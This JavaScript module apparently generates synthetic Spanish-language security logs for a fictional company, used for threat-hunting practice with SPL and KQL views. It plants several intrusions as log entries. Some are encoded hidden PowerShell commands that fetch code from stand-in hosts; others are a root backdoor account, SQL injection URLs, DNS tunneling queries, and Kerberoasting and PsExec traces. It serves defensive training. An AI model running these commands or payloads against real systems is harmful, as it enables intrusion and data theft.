/*
 * Un día de registros de Quilla, una empresa ficticia: lunes 14 de diciembre de 2026.
 * La hora se maneja como UTC−5 y se guarda sin zona para que se vea igual en cualquier celular.
 * Solo usa redes reservadas para documentación (192.0.2.0/24, 198.51.100.0/24 y 203.0.113.0/24).
 */
import { crearAzar } from '../azar.js'
import { bytesABase64 } from '../codec.js'

const DIA = Date.UTC(2026, 11, 14)
export const INICIO = DIA
export const AHORA = DIA + 86_400_000
const h = (hh, mm = 0, ss = 0) => DIA + ((hh * 60 + mm) * 60 + ss) * 1000

export const personas = [
  ['mrojas', 'Operaciones', 'PC-OPER-03', '10.20.10.33'],
  ['lvargas', 'Contabilidad', 'PC-CONTA-04', '10.20.10.24'],
  ['jquispe', 'Ventas', 'PC-VENTAS-02', '10.20.10.32'],
  ['rsalas', 'Gerencia', 'PC-GER-01', '10.20.10.11'],
  ['cmendoza', 'Ventas', 'PC-VENTAS-07', '10.20.10.37'],
  ['aflores', 'Contabilidad', 'PC-CONTA-02', '10.20.10.22'],
  ['dtorres', 'TI', 'PC-TI-01', '10.20.20.8'],
  ['pcastro', 'TI', 'PC-TI-02', '10.20.20.9'],
  ['kruiz', 'Recursos Humanos', 'PC-RRHH-01', '10.20.10.41'],
  ['nparedes', 'Logística', 'PC-LOG-01', '10.20.10.51'],
  ['fgamarra', 'Logística', 'PC-LOG-02', '10.20.10.52'],
  ['ytello', 'Ventas', 'PC-VENTAS-03', '10.20.10.34'],
  ['ocardenas', 'Operaciones', 'PC-OPER-01', '10.20.10.61'],
  ['bsoto', 'Operaciones', 'PC-OPER-02', '10.20.10.62'],
  ['ehuaman', 'Contabilidad', 'PC-CONTA-01', '10.20.10.21'],
  ['gpalacios', 'Legal', 'PC-LEGAL-01', '10.20.10.71'],
  ['vnunez', 'Marketing', 'PC-MKT-01', '10.20.10.81'],
  ['icampos', 'Marketing', 'PC-MKT-02', '10.20.10.82'],
  ['sleon', 'Compras', 'PC-COMP-01', '10.20.10.91'],
  ['warias', 'Ventas', 'PC-VENTAS-04', '10.20.10.35'],
].map(([user, area, equipo, ip]) => ({ user, area, equipo, ip }))

export const servidores = {
  'SRV-DC01': '10.20.30.5',
  web01: '10.20.30.10',
  'SRV-RDP01': '10.20.30.11',
  'SRV-FILES01': '10.20.30.20',
  'SRV-APP01': '10.20.30.31',
  'SRV-BACKUP': '10.20.30.50',
}

const NOMBRES = {
  4624: 'Inicio de sesión correcto',
  4625: 'Inicio de sesión fallido',
  4634: 'Cierre de sesión',
  4672: 'Privilegios especiales asignados',
  4688: 'Proceso creado',
  4698: 'Tarea programada creada',
  4720: 'Cuenta de usuario creada',
  4724: 'Intento de restablecer una contraseña',
  4732: 'Usuario agregado a un grupo local',
  4740: 'Cuenta bloqueada',
  4767: 'Cuenta desbloqueada',
  4768: 'Se pidió un TGT de Kerberos',
  4769: 'Se pidió un ticket de servicio de Kerberos',
  5140: 'Acceso a una carpeta compartida',
  7045: 'Servicio nuevo instalado',
  1102: 'Registro de seguridad borrado',
}

const aPowerShell = (texto) => bytesABase64(new Uint8Array([...texto].flatMap((c) => [c.charCodeAt(0), 0])))

function generar() {
  const az = crearAzar(20261214)
  const filas = { windows: [], sysmon: [], firewall: [], dns: [], web: [], linux: [], correo: [], entra: [] }
  const win = (t, host, EventCode, x) => filas.windows.push({ _time: t, host, EventCode, name: NOMBRES[EventCode], ...x })
  const sys = (t, host, EventCode, x) => filas.sysmon.push({ _time: t, host, EventCode, ...x })
  const fw = (t, x) => filas.firewall.push({ _time: t, host: 'FGT-LIMA', ...x })
  const dns = (t, src_ip, query, record_type, answer) => filas.dns.push({ _time: t, host: 'SRV-DC01', src_ip, query, record_type, answer })
  const web = (t, src_ip, method, uri, status, bytes, useragent) => filas.web.push({ _time: t, host: 'web01', src_ip, method, uri, status, bytes, useragent })
  const lin = (t, process, message, x = {}) => filas.linux.push({ _time: t, host: 'web01', process, message, ...x })
  const mail = (t, sender, recipient, subject, x = {}) => filas.correo.push({ _time: t, host: 'mx01', sender, recipient, subject, action: 'delivered', spf: 'pass', ...x })
  const ent = (t, user, src_ip, country, app, x = {}) => filas.entra.push({ _time: t, host: 'entra', user, src_ip, country, app, result: 'success', code: '0', reason: 'Correcto', ...x })
  const hash = () => Array.from({ length: 64 }, () => '0123456789abcdef'[az.entero(0, 15)]).join('')
  const eq = 'C:\\Windows\\System32\\'
  const DC = 'SRV-DC01'

  /* ---------- Actividad normal ---------- */
  const programas = [
    ['chrome.exe', 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', '"chrome.exe"'],
    ['OUTLOOK.EXE', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', '"OUTLOOK.EXE"'],
    ['EXCEL.EXE', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', '"EXCEL.EXE" "C:\\Users\\Documentos\\reporte.xlsx"'],
    ['WINWORD.EXE', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', '"WINWORD.EXE" /n "C:\\Users\\Documentos\\carta.docx"'],
    ['ms-teams.exe', 'C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe', '"ms-teams.exe"'],
    ['AcroRd32.exe', 'C:\\Program Files\\Adobe\\Acrobat\\AcroRd32.exe', '"AcroRd32.exe"'],
  ].map((p) => [...p, hash()])
  const explorador = 'C:\\Windows\\explorer.exe'
  const dominios = ['correo.nube.example', 'documentos.nube.example', 'noticias.example', 'banco.example', 'mapas.example', 'proveedor-logistica.example', 'capacitacion.example', 'portal.quilla.example', 'actualizaciones.sistema.example', 'video.example']
  const publica = () => `${az.elegir(['198.51.100', '203.0.113'])}.${az.entero(100, 250)}`
  const ipDominio = Object.fromEntries(dominios.map((d) => [d, publica()]))
  const salida = '198.51.100.1'

  for (const p of personas) {
    const llegada = h(8, 0) + az.entero(-25, 35) * 60_000 + az.entero(0, 59) * 1000
    const salidaT = h(17, 45) + az.entero(0, 80) * 60_000
    win(llegada, p.equipo, 4624, { user: p.user, src_ip: p.ip, LogonType: 2 })
    win(llegada + 1000, DC, 4768, { user: p.user, src_ip: p.ip, TicketEncryption: '0x12' })
    ent(llegada + 90_000, p.user, salida, 'PE', 'Microsoft 365')
    for (let i = az.entero(2, 5); i > 0; i--) {
      const t = llegada + az.entero(5, 520) * 60_000
      win(t, DC, 4769, { user: p.user, src_ip: p.ip, service: az.elegir(['SRV-FILES01$', 'SRV-APP01$', 'SRV-DC01$']), TicketEncryption: '0x12' })
      win(t + 1000, 'SRV-FILES01', 4624, { user: p.user, src_ip: p.ip, LogonType: 3 })
      win(t + 1500, 'SRV-FILES01', 5140, { user: p.user, src_ip: p.ip, share: `\\\\*\\${p.area.split(' ')[0]}` })
    }
    if (az.probable(0.45)) {
      for (let i = az.entero(1, 3); i > 0; i--) win(llegada - i * 14_000, p.equipo, 4625, { user: p.user, src_ip: p.ip, LogonType: 2, SubStatus: '0xC000006A' })
    }
    win(salidaT, p.equipo, 4634, { user: p.user, LogonType: 2 })
    for (let i = az.entero(1, 3); i > 0; i--) ent(llegada + az.entero(30, 500) * 60_000, p.user, salida, 'PE', az.elegir(['Microsoft 365', 'Teams', 'CRM Ventas', 'Portal RR. HH.']))

    for (let i = az.entero(9, 15); i > 0; i--) {
      const [, ruta, cmd, sha] = az.elegir(programas)
      sys(llegada + az.entero(1, 540) * 60_000, p.equipo, 1, { user: p.user, Image: ruta, ParentImage: explorador, CommandLine: cmd, SHA256: sha })
    }
    for (let i = az.entero(30, 46); i > 0; i--) {
      const t = llegada + az.entero(1, 560) * 60_000 + az.entero(0, 59) * 1000
      const d = az.elegir(dominios)
      dns(t, p.ip, d, 'A', ipDominio[d])
      fw(t + 300, { action: 'accept', srcip: p.ip, srcport: az.entero(49152, 65535), dstip: ipDominio[d], dstport: az.probable(0.94) ? 443 : 80, service: 'HTTPS', app: 'SSL', sentbyte: az.entero(900, 90_000), rcvdbyte: az.entero(4_000, 2_400_000), duration: az.entero(1, 300), policyid: 5 })
      if (az.probable(0.12)) sys(t + 350, p.equipo, 3, { user: p.user, Image: programas[0][1], DestinationIp: ipDominio[d], DestinationPort: 443 })
      if (az.probable(0.1)) sys(t, p.equipo, 22, { user: p.user, Image: programas[0][1], QueryName: d })
    }
    if (az.probable(0.6)) sys(llegada + az.entero(60, 400) * 60_000, p.equipo, 11, { user: p.user, Image: programas[0][1], TargetFilename: `C:\\Users\\${p.user}\\Downloads\\${az.elegir(['cotizacion.pdf', 'acta.docx', 'guia_remision.pdf', 'lista.xlsx'])}` })
  }

  for (const s of ['SRV-DC01', 'SRV-FILES01', 'SRV-APP01', 'SRV-RDP01', 'SRV-BACKUP']) {
    for (let i = 0; i < 12; i++) win(h(i * 2, az.entero(0, 50), az.entero(0, 59)), s, 4624, { user: 'SYSTEM', src_ip: '-', LogonType: 5 })
  }

  /* TI hace su trabajo */
  win(h(9, 40, 12), DC, 4740, { user: 'SYSTEM', target_user: 'kruiz', src_host: 'PC-RRHH-01' })
  for (let i = 0; i < 5; i++) win(h(9, 38, 10 + i * 20), 'PC-RRHH-01', 4625, { user: 'kruiz', src_ip: '10.20.10.41', LogonType: 2, SubStatus: '0xC000006A' })
  win(h(9, 44, 3), DC, 4724, { user: 'dtorres', target_user: 'kruiz' })
  win(h(9, 44, 21), DC, 4767, { user: 'dtorres', target_user: 'kruiz' })
  win(h(10, 15, 40), 'SRV-APP01', 4698, { user: 'dtorres', TaskName: '\\Mantenimiento\\LimpiezaRegistros', CommandLine: 'powershell.exe -File C:\\Scripts\\limpieza.ps1' })
  win(h(10, 14, 58), 'SRV-APP01', 4624, { user: 'dtorres', src_ip: '10.20.20.8', LogonType: 10 })
  win(h(10, 14, 58), 'SRV-APP01', 4672, { user: 'dtorres' })
  win(h(15, 30, 9), 'SRV-FILES01', 4624, { user: 'pcastro', src_ip: '10.20.20.9', LogonType: 10 })
  win(h(15, 30, 9), 'SRV-FILES01', 4672, { user: 'pcastro' })
  sys(h(10, 2, 11), 'PC-TI-01', 1, { user: 'dtorres', Image: eq + 'WindowsPowerShell\\v1.0\\powershell.exe', ParentImage: explorador, CommandLine: 'powershell.exe -File C:\\Scripts\\inventario.ps1', SHA256: hash() })
  sys(h(11, 47, 2), 'PC-TI-02', 1, { user: 'pcastro', Image: eq + 'WindowsPowerShell\\v1.0\\powershell.exe', ParentImage: explorador, CommandLine: 'powershell.exe Get-Service', SHA256: hash() })

  /* ---------- Falsos positivos ---------- */
  for (let i = 0; i < 144; i++) win(h(0, 4, 30) + i * 600_000, 'SRV-FILES01', 4625, { user: 'svc_impresion', src_ip: '10.20.30.31', LogonType: 3, SubStatus: '0xC0000071' })
  win(h(1, 0, 2), 'SRV-FILES01', 4624, { user: 'svc_backup', src_ip: '10.20.30.50', LogonType: 3 })
  for (let i = 0; i < 9; i++) fw(h(1, 2 + i * 4, 10), { action: 'accept', srcip: '10.20.30.50', srcport: 50200 + i, dstip: '198.51.100.200', dstport: 443, service: 'HTTPS', app: 'Respaldo.Nube', sentbyte: 4_530_000_000 + az.entero(0, 90_000_000), rcvdbyte: az.entero(8_000_000, 20_000_000), duration: 230, policyid: 8 })
  dns(h(1, 1, 58), '10.20.30.50', 'respaldo.nube.example', 'A', '198.51.100.200')
  const puertosEscaner = az.barajar([21, 22, 23, 25, 53, 80, 88, 110, 111, 135, 139, 143, 161, 389, 443, 445, 465, 587, 636, 993, 995, 1433, 1521, 2049, 3128, 3306, 3389, 5432, 5900, 5985, 5986, 6379, 8000, 8080, 8443, 9200, 9997, 27017])
  let paso = 0
  for (const destino of ['10.20.10.21', '10.20.10.24', '10.20.10.33', '10.20.10.37', '10.20.10.41', '10.20.10.71', '10.20.20.8', '10.20.20.9', '10.20.10.11', '10.20.10.52']) {
    for (const dp of puertosEscaner) fw(h(22, 0, 5) + paso++ * 1100, { action: 'deny', srcip: '10.20.30.200', srcport: az.entero(40000, 60000), dstip: destino, dstport: dp, service: `tcp/${dp}`, app: '-', sentbyte: 0, rcvdbyte: 0, duration: 0, policyid: 0 })
  }
  for (let i = 0; i < 26; i++) fw(h(5, 10, 0) + i * 700, { action: 'deny', srcip: '203.0.113.9', srcport: 40000 + i, dstip: '198.51.100.10', dstport: puertosEscaner[i], service: `tcp/${puertosEscaner[i]}`, app: '-', sentbyte: 0, rcvdbyte: 0, duration: 0, policyid: 0 })

  /* ---------- Intrusión 1: spraying por RDP y todo lo que sigue ---------- */
  const MALA = '203.0.113.45'
  const atacadas = [...personas.slice(0, 19).map((p) => p.user), 'administrador', 'admin', 'soporte', 'prueba', 'test']
  let n = 0
  for (let ronda = 0; ronda < 13; ronda++) {
    for (const u of atacadas) {
      const falsa = ['administrador', 'admin', 'soporte', 'prueba', 'test'].includes(u)
      win(h(2, 14, 5) + n * 4300 + az.entero(0, 900), 'SRV-RDP01', 4625, { user: u, src_ip: MALA, LogonType: 3, SubStatus: falsa ? '0xC0000064' : '0xC000006A' })
      n++
    }
  }
  win(h(2, 37, 12), 'SRV-RDP01', 4624, { user: 'mrojas', src_ip: MALA, LogonType: 10 })
  win(h(2, 37, 12), 'SRV-RDP01', 4672, { user: 'mrojas' })
  const codificado = `powershell.exe -nop -w hidden -enc ${aPowerShell('Invoke-RestMethod http://198.51.100.23/estado')}`
  win(h(2, 41, 33), 'SRV-RDP01', 4688, { user: 'mrojas', process: eq + 'WindowsPowerShell\\v1.0\\powershell.exe', parent_process: eq + 'cmd.exe', CommandLine: codificado })
  sys(h(2, 41, 33), 'SRV-RDP01', 1, { user: 'mrojas', Image: eq + 'WindowsPowerShell\\v1.0\\powershell.exe', ParentImage: eq + 'cmd.exe', CommandLine: codificado, SHA256: hash() })
  win(h(2, 44, 10), 'SRV-RDP01', 4720, { user: 'mrojas', target_user: 'soporte_ti' })
  win(h(2, 45, 2), 'SRV-RDP01', 4732, { user: 'mrojas', target_user: 'soporte_ti', group: 'Administradores' })
  win(h(2, 48, 20), 'SRV-RDP01', 4698, { user: 'soporte_ti', TaskName: '\\ActualizadorQuilla', CommandLine: 'C:\\Users\\Public\\sync.exe' })
  sys(h(2, 47, 51), 'SRV-RDP01', 11, { user: 'soporte_ti', Image: eq + 'WindowsPowerShell\\v1.0\\powershell.exe', TargetFilename: 'C:\\Users\\Public\\sync.exe' })
  for (let i = 0; i < 338; i++) {
    const t = h(2, 52, 7) + i * 60_000 + (i ? az.entero(-2, 2) * 1000 : 0)
    fw(t, { action: 'accept', srcip: '10.20.30.11', srcport: 51820 + i, dstip: '198.51.100.23', dstport: 443, service: 'HTTPS', app: 'SSL', sentbyte: i ? 830 + az.entero(0, 30) : 842, rcvdbyte: i ? 1290 + az.entero(0, 40) : 1310, duration: 3, policyid: 12 })
    if (i % 6 === 0) sys(t, 'SRV-RDP01', 3, { user: 'SYSTEM', Image: 'C:\\Users\\Public\\sync.exe', DestinationIp: '198.51.100.23', DestinationPort: 443 })
  }
  const cuentasServicio = ['svc_sql', 'svc_web', 'svc_backup', 'svc_impresion', 'svc_crm', 'svc_monitoreo', 'svc_correo', 'svc_antivirus', 'svc_erp', 'svc_reportes', 'svc_ftp', 'svc_wiki', 'svc_turnos', 'svc_almacen', 'svc_planilla', 'svc_portal', 'svc_api', 'svc_escaner']
  cuentasServicio.forEach((s, i) => win(h(2, 58, 4) + i * 1900, DC, 4769, { user: 'mrojas', src_ip: '10.20.30.11', service: s, TicketEncryption: '0x17' }))
  win(h(3, 6, 40), 'SRV-FILES01', 4624, { user: 'svc_sql', src_ip: '10.20.30.11', LogonType: 3 })
  win(h(3, 6, 52), 'SRV-FILES01', 5140, { user: 'svc_sql', src_ip: '10.20.30.11', share: '\\\\*\\ADMIN$' })
  win(h(3, 6, 55), 'SRV-FILES01', 7045, { user: 'svc_sql', service: 'PSEXESVC', service_file: '%SystemRoot%\\PSEXESVC.exe' })
  dns(h(3, 11, 50), '10.20.30.20', 'transfer.almacen-archivos.example', 'A', '198.51.100.77')
  for (let i = 0; i < 6; i++) fw(h(3, 12 + i, 4), { action: 'accept', srcip: '10.20.30.20', srcport: 52010 + i, dstip: '198.51.100.77', dstport: 443, service: 'HTTPS', app: 'SSL', sentbyte: 751_000_000 + az.entero(0, 2_000_000), rcvdbyte: az.entero(200_000, 900_000), duration: 55, policyid: 12 })
  win(h(3, 20, 44), 'SRV-RDP01', 1102, { user: 'soporte_ti' })

  /* ---------- Intrusión 2: fuerza bruta por SSH en web01 ---------- */
  const SSH = '192.0.2.66'
  const nombres = ['admin', 'root', 'test', 'oracle', 'postgres', 'ubuntu', 'git', 'user', 'deploy']
  for (let i = 0; i < 186; i++) {
    const u = nombres[i % nombres.length]
    const existe = u === 'root' || u === 'deploy'
    lin(h(2, 2, 11) + i * 5600, 'sshd', `Failed password for ${existe ? '' : 'invalid user '}${u} from ${SSH} port ${51000 + i} ssh2`, { user: u, src_ip: SSH, action: 'failure' })
  }
  lin(h(2, 19, 40), 'sshd', `Accepted password for deploy from ${SSH} port 51877 ssh2`, { user: 'deploy', src_ip: SSH, action: 'success' })
  lin(h(2, 21, 3), 'sudo', 'deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash', { user: 'deploy' })
  lin(h(2, 24, 18), 'useradd', 'new user: name=sysupd, UID=0, GID=0, home=/var/lib/sysupd, shell=/bin/bash', { user: 'root' })
  for (const [hh, mm] of [[10, 5], [16, 40]]) lin(h(hh, mm, 7), 'sshd', 'Accepted publickey for deploy from 10.20.20.8 port 50122 ssh2', { user: 'deploy', src_ip: '10.20.20.8', action: 'success' })
  for (let i = 0; i < 24; i++) lin(h(i, 17, 1), 'CRON', '(root) CMD (run-parts --report /etc/cron.hourly)', { user: 'root' })
  for (let i = 0; i < 4; i++) lin(h(9 + i * 3, 31, 12), 'sudo', 'deploy : TTY=pts/1 ; PWD=/srv/portal ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx', { user: 'deploy' })

  /* ---------- Intrusión 3: factura con macro ---------- */
  const FALSO = 'facturacion@quilla-pagos.example'
  const asunto = 'Factura pendiente N.° 2291'
  ;[['lvargas', 'delivered'], ['aflores', 'delivered'], ['ehuaman', 'delivered'], ['sleon', 'delivered'], ['rsalas', 'blocked'], ['gpalacios', 'blocked']].forEach(([u, action], i) =>
    mail(h(9, 12, 30 + i), FALSO, `${u}@quilla.example`, asunto, { attachment: 'Factura_2291.docm', action, spf: 'fail' }),
  )
  const word = programas[3][1]
  const ps = eq + 'WindowsPowerShell\\v1.0\\powershell.exe'
  sys(h(9, 25, 58), 'PC-CONTA-04', 1, { user: 'lvargas', Image: word, ParentImage: programas[1][1], CommandLine: '"WINWORD.EXE" /n "C:\\Users\\lvargas\\Downloads\\Factura_2291.docm"', SHA256: programas[3][3] })
  sys(h(9, 26, 14), 'PC-CONTA-04', 1, { user: 'lvargas', Image: ps, ParentImage: word, CommandLine: `powershell.exe -w hidden -enc ${aPowerShell('Invoke-RestMethod http://cdn.quilla-pagos.example/a')}`, SHA256: hash() })
  sys(h(9, 26, 16), 'PC-CONTA-04', 22, { user: 'lvargas', Image: ps, QueryName: 'cdn.quilla-pagos.example' })
  dns(h(9, 26, 16), '10.20.10.24', 'cdn.quilla-pagos.example', 'A', '198.51.100.140')
  sys(h(9, 26, 17), 'PC-CONTA-04', 3, { user: 'lvargas', Image: ps, DestinationIp: '198.51.100.140', DestinationPort: 443 })
  fw(h(9, 26, 17), { action: 'accept', srcip: '10.20.10.24', srcport: 50991, dstip: '198.51.100.140', dstport: 443, service: 'HTTPS', app: 'SSL', sentbyte: 1204, rcvdbyte: 684_112, duration: 4, policyid: 5 })
  sys(h(9, 26, 20), 'PC-CONTA-04', 11, { user: 'lvargas', Image: ps, TargetFilename: 'C:\\Users\\Public\\update.exe' })
  sys(h(9, 26, 31), 'PC-CONTA-04', 1, { user: 'lvargas', Image: 'C:\\Users\\Public\\update.exe', ParentImage: ps, CommandLine: 'C:\\Users\\Public\\update.exe -s', SHA256: hash() })

  const asuntos = ['Reunión de seguimiento', 'Cotización solicitada', 'Informe semanal', 'Boletín de novedades', 'Confirmación de pedido', 'Actualización de contrato', 'Minuta de la reunión']
  const remitentes = ['ventas@proveedor-logistica.example', 'boletin@capacitacion.example', 'avisos@banco.example', 'contacto@noticias.example']
  for (let i = 0; i < 150; i++) {
    const interno = az.probable(0.6)
    const de = interno ? `${az.elegir(personas).user}@quilla.example` : az.elegir(remitentes)
    mail(h(8) + az.entero(0, 590) * 60_000, de, `${az.elegir(personas).user}@quilla.example`, az.elegir(asuntos), az.probable(0.2) ? { attachment: az.elegir(['cotizacion.pdf', 'informe.xlsx', 'contrato.pdf']) } : {})
  }

  /* ---------- Intrusión 4: túnel DNS ---------- */
  const letras = 'abcdefghijklmnopqrstuvwxyz234567'
  for (let i = 0; i < 640; i++) {
    const bloque = Array.from({ length: 52 }, () => letras[az.entero(0, 31)]).join('')
    dns(h(14, 5, 2) + i * 1880, '10.20.10.37', `${bloque}.t1.actualiza-cdn.example`, 'TXT', '-')
  }

  /* ---------- Intrusión 5: ataque web ---------- */
  const agentes = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0', 'Mozilla/5.0 (iPhone; CPU iPhone OS 26_1) Safari/605.1', 'Mozilla/5.0 (Linux; Android 16) Chrome/143.0 Mobile']
  const paginas = [['/', 8120], ['/producto?id=12', 6240], ['/producto?id=7', 6188], ['/contacto', 3310], ['/nosotros', 4021], ['/buscar?q=bomba', 5210], ['/estilos.css', 14_120], ['/carrito', 2980]]
  for (let i = 0; i < 520; i++) {
    const [u, b] = az.elegir(paginas)
    const st = az.probable(0.93) ? 200 : az.probable(0.6) ? 304 : 404
    web(h(6) + az.entero(0, 1040) * 60_000 + az.entero(0, 59_000), publica(), az.probable(0.94) ? 'GET' : 'POST', st === 404 ? '/favicon.ico' : u, st, st === 200 ? b + az.entero(-60, 60) : st === 304 ? 0 : 153, az.elegir(agentes))
  }
  const ATQ = '203.0.113.88'
  const rutas = ['admin', 'login', 'backup', 'old', 'test', 'api', 'uploads', 'phpmyadmin', 'wp-admin', 'config', 'db', 'dev', 'private', 'server-status', 'panel', 'git', 'env', 'console', 'intranet', 'temp']
  for (let i = 0; i < 260; i++) {
    const r = rutas[i % rutas.length] + (i >= rutas.length ? (i % 3 ? i : `.${az.elegir(['zip', 'bak', 'txt'])}`) : '')
    web(h(11, 3, 0) + i * 1400, ATQ, 'GET', `/${r}`, 404, 153, 'gobuster/3.6')
  }
  const inyecciones = [
    ['/producto?id=1%27', 500, 612],
    ['/producto?id=1%27%20OR%20%271%27=%271', 200, 48_213],
    ['/producto?id=1+ORDER+BY+5--', 200, 6240],
    ['/producto?id=1+ORDER+BY+9--', 500, 612],
    ['/producto?id=1+UNION+SELECT+user,pass+FROM+usuarios--', 500, 612],
  ]
  inyecciones.forEach(([u, st, b], i) => web(h(11, 14, 10) + i * 21_000, ATQ, 'GET', u, st, b, 'Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0'))

  /* ---------- Intrusión 6: identidades en la nube ---------- */
  ent(h(8, 5, 12), 'jquispe', salida, 'PE', 'Microsoft 365')
  ent(h(8, 17, 40), 'jquispe', '192.0.2.140', 'NL', 'Microsoft 365')
  for (let i = 0; i < 14; i++) ent(h(13, 22, 4) + i * 74_000, 'rsalas', '192.0.2.201', 'BR', 'Microsoft 365', { result: 'failure', code: '500121', reason: 'La persona rechazó la solicitud de MFA' })
  ent(h(13, 40, 9), 'rsalas', '192.0.2.201', 'BR', 'Microsoft 365')
  for (const [u, k] of [['warias', 2], ['icampos', 1], ['bsoto', 1]]) for (let i = 0; i < k; i++) ent(h(9 + i, 12, 30), u, salida, 'PE', 'Microsoft 365', { result: 'failure', code: '50126', reason: 'Usuario o contraseña incorrectos' })

  for (const k of Object.keys(filas)) filas[k].sort((a, b) => a._time - b._time)
  return filas
}

let cache
export const registros = () => (cache ??= generar())

/* ------------------------------------------------------------------ */
/* Vista para SPL                                                      */
/* ------------------------------------------------------------------ */

export const indices = {
  windows: { sourcetype: 'WinEventLog', d: 'Seguridad y sistema de Windows', cols: ['_time', 'host', 'EventCode', 'name', 'user', 'src_ip', 'LogonType'] },
  sysmon: { sourcetype: 'XmlWinEventLog:Sysmon', d: 'Procesos, conexiones, archivos y DNS por equipo', cols: ['_time', 'host', 'EventCode', 'user', 'Image', 'ParentImage', 'CommandLine'] },
  firewall: { sourcetype: 'fortigate_traffic', d: 'Tráfico del FortiGate', cols: ['_time', 'action', 'srcip', 'dstip', 'dstport', 'sentbyte', 'rcvdbyte', 'policyid'] },
  dns: { sourcetype: 'dns', d: 'Consultas al DNS interno', cols: ['_time', 'src_ip', 'query', 'record_type', 'answer'] },
  web: { sourcetype: 'nginx:access', d: 'Peticiones al servidor web01', cols: ['_time', 'src_ip', 'method', 'uri', 'status', 'bytes', 'useragent'] },
  linux: { sourcetype: 'linux_secure', d: 'SSH, sudo y cuentas en web01', cols: ['_time', 'host', 'process', 'user', 'src_ip', 'message'] },
  correo: { sourcetype: 'mail', d: 'Correos recibidos', cols: ['_time', 'sender', 'recipient', 'subject', 'attachment', 'action', 'spf'] },
  entra: { sourcetype: 'azure:signin', d: 'Inicios de sesión en la nube', cols: ['_time', 'user', 'src_ip', 'country', 'app', 'result', 'reason'] },
}

const crudo = (r) =>
  Object.entries(r)
    .filter(([k]) => !k.startsWith('_'))
    .map(([k, v]) => `${k}=${typeof v === 'string' && /\s/.test(v) ? `"${v}"` : v}`)
    .join(' ')

let cacheSpl
export function filasSpl() {
  if (cacheSpl) return cacheSpl
  cacheSpl = {}
  for (const [i, filas] of Object.entries(registros())) {
    cacheSpl[i] = filas.map((r) => {
      const x = { ...r, index: i, sourcetype: indices[i].sourcetype }
      x._raw = crudo(r)
      return x
    })
  }
  return cacheSpl
}

/* ------------------------------------------------------------------ */
/* Vista para KQL: mismos hechos con las tablas y columnas de Microsoft */
/* ------------------------------------------------------------------ */

const base = (r) => ({ TimeGenerated: new Date(r._time) })
const archivo = (ruta) => (ruta ? ruta.split('\\').at(-1) : '')
const deQuilla = (u) => (u === 'SYSTEM' ? 'NT AUTHORITY\\SYSTEM' : `QUILLA\\${u}`)

const ACTORES = new Set([4688, 4698, 4720, 4724, 4732, 4740, 4767, 5140, 1102, 4672])

function securityEvent(r) {
  const actor = ACTORES.has(r.EventCode)
  return {
    ...base(r),
    Computer: r.host,
    EventID: r.EventCode,
    Activity: `${r.EventCode} - ${r.name}`,
    Account: deQuilla(r.user),
    TargetUserName: r.group || r.target_user || (actor ? '' : r.user),
    SubjectUserName: actor ? r.user : '-',
    MemberName: r.EventCode === 4732 ? deQuilla(r.target_user) : '',
    IpAddress: r.src_ip || '',
    LogonType: r.LogonType ?? null,
    SubStatus: r.SubStatus || '',
    NewProcessName: r.process || '',
    ParentProcessName: r.parent_process || '',
    CommandLine: r.CommandLine || '',
    ServiceName: r.service || '',
    TicketEncryptionType: r.TicketEncryption || '',
    ShareName: r.share || '',
    TaskName: r.TaskName || '',
  }
}

export const tablas = {
  SecurityEvent: { d: 'Seguridad de Windows', de: (f) => f.windows.filter((r) => r.EventCode !== 7045).map(securityEvent) },
  Event: {
    d: 'Otros registros de Windows, como Sistema',
    de: (f) =>
      f.windows
        .filter((r) => r.EventCode === 7045)
        .map((r) => ({ ...base(r), Computer: r.host, EventLog: 'System', Source: 'Service Control Manager', EventID: 7045, UserName: deQuilla(r.user), RenderedDescription: `A service was installed in the system. Service Name: ${r.service} Service File Name: ${r.service_file}` })),
  },
  DeviceProcessEvents: {
    d: 'Procesos vistos por Defender',
    de: (f) =>
      f.sysmon
        .filter((r) => r.EventCode === 1)
        .map((r) => ({ ...base(r), DeviceName: r.host, AccountName: r.user, ActionType: 'ProcessCreated', FileName: archivo(r.Image), FolderPath: r.Image, ProcessCommandLine: r.CommandLine, SHA256: r.SHA256, InitiatingProcessFileName: archivo(r.ParentImage), InitiatingProcessFolderPath: r.ParentImage })),
  },
  DeviceNetworkEvents: {
    d: 'Conexiones y consultas DNS por proceso',
    de: (f) =>
      f.sysmon
        .filter((r) => r.EventCode === 3 || r.EventCode === 22)
        .map((r) => ({ ...base(r), DeviceName: r.host, InitiatingProcessAccountName: r.user, ActionType: r.EventCode === 3 ? 'ConnectionSuccess' : 'DnsConnectionInspected', InitiatingProcessFileName: archivo(r.Image), InitiatingProcessFolderPath: r.Image, RemoteIP: r.DestinationIp || '', RemotePort: r.DestinationPort ?? null, RemoteUrl: r.QueryName || '' })),
  },
  DeviceFileEvents: {
    d: 'Archivos creados',
    de: (f) =>
      f.sysmon
        .filter((r) => r.EventCode === 11)
        .map((r) => ({ ...base(r), DeviceName: r.host, ActionType: 'FileCreated', FileName: archivo(r.TargetFilename), FolderPath: r.TargetFilename, InitiatingProcessFileName: archivo(r.Image), InitiatingProcessAccountName: r.user })),
  },
  CommonSecurityLog: {
    d: 'Tráfico del FortiGate',
    de: (f) =>
      f.firewall.map((r) => ({ ...base(r), Computer: r.host, DeviceVendor: 'Fortinet', DeviceProduct: 'Fortigate', DeviceAction: r.action, SourceIP: r.srcip, SourcePort: r.srcport, DestinationIP: r.dstip, DestinationPort: r.dstport, ApplicationProtocol: r.app, SentBytes: r.sentbyte, ReceivedBytes: r.rcvdbyte })),
  },
  DnsEvents: { d: 'Consultas al DNS interno', de: (f) => f.dns.map((r) => ({ ...base(r), Computer: r.host, ClientIP: r.src_ip, Name: r.query, QueryType: r.record_type, IPAddresses: r.answer })) },
  AccesosWeb_CL: { d: 'Peticiones a web01 (tabla propia)', de: (f) => f.web.map((r) => ({ ...base(r), Computer: r.host, SrcIp: r.src_ip, Method: r.method, Uri: r.uri, Status: r.status, Bytes: r.bytes, UserAgent: r.useragent })) },
